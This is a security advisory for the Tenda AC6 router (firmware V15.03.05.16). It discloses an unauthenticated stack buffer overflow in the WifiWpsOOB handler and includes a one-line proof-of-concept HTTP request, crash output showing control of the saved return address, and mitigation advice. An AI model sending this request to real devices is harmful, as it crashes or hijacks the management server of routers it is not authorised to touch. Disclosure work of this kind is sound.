# Tenda AC6 — Pre-Authentication Stack Buffer Overflow in `WifiWpsOOB` (`index`)

| Field | Value |
|---|---|
| **Product** | Tenda AC6 (AC1200 wireless router) |
| **Firmware** | V15.03.05.16 (`US_AC6V1.0BR_V15.03.05.16_multi_TD01`) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow (`sprintf` with attacker string) |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Saved return address control (`pc = 0x41414140`) and denial of service of the root httpd |
| **Status** | Confirmed (vendor httpd under qemu-arm-static) |
| **CVE ID** | *Submitted — VulDB entry (2026-12-17)* |
| **Disclosure** | Public advisory (this repository) |

> **Cross-model note.** Same `formWifiWpsOOB` handler family as CVE26 (AC15) and
> CVE29 (AC18); identical 31/36-byte boundary and marker PC.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/wifiwpsoob_overflow.py` | Sends the control and overflow requests |
| `evidence/terminal-ac6-wps-oob.png` | Terminal capture of control / boundary / trigger |

---

## 1. Summary

`/goform/WifiWpsOOB/x.jpg` is reachable without a session cookie. `formWifiWpsOOB`
builds `sprintf(fp-0x1c, "%s;%s", index, "0")` into a short stack buffer whose saved
`pc` sits at `fp`; no stack canary. A 31-byte index partially overwrites the saved
pc (`si_addr=0x3b414140`) and 36 bytes fully controls it (`0x41414140`).

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formWifiWpsOOB` |
| Sink | `sprintf(fp-0x1c, "%s;%s", index, "0")` |
| Saved `pc` | ~32 bytes from the buffer |

## 3. Proof of concept

```
GET /goform/WifiWpsOOB/x.jpg?index=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

Observed (vendor httpd, qemu-arm-static):

```
control  index=1    http=200  alive=yes
i31      A*31       http=200  alive=no   si_addr=0x3b414140
i36      A*36       http=200  alive=no   si_addr=0x41414140
```

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address / program counter control.
- Denial of service of the management plane.
- No ROP chain or code execution was constructed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: bound the `index` parameter, replace `sprintf` with a
  length-limited format, and require authentication for `WifiWpsOOB`.

## 6. Evidence and limitations

- Dynamic: control / boundary / trigger runs on the vendor `httpd`.
- Not exercised: physical hardware, WAN-side reachability, ROP beyond the marker PC.

## 7. Timeline

- 2026-12-17 — reproduced; advisory prepared and submitted.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/terminal-ac6-wps-oob.png)

*Figure 1 — AC6 control alive; 31/36-byte index overwrite the saved pc.*

![Figure 2](evidence/vendor-01-product-page.png)

*Figure 2 — Tenda official page (01_Tenda官网_AC6产品支持页_CN).*

![Figure 3](evidence/vendor-02-firmware-v15.03.05.16.png)

*Figure 3 — Tenda official page (02_Tenda官网_AC6_V1).*

![Figure 4](evidence/vendor-03-firmware-detail.png)

*Figure 4 — Tenda official page (03_Tenda官网_AC6v1).*

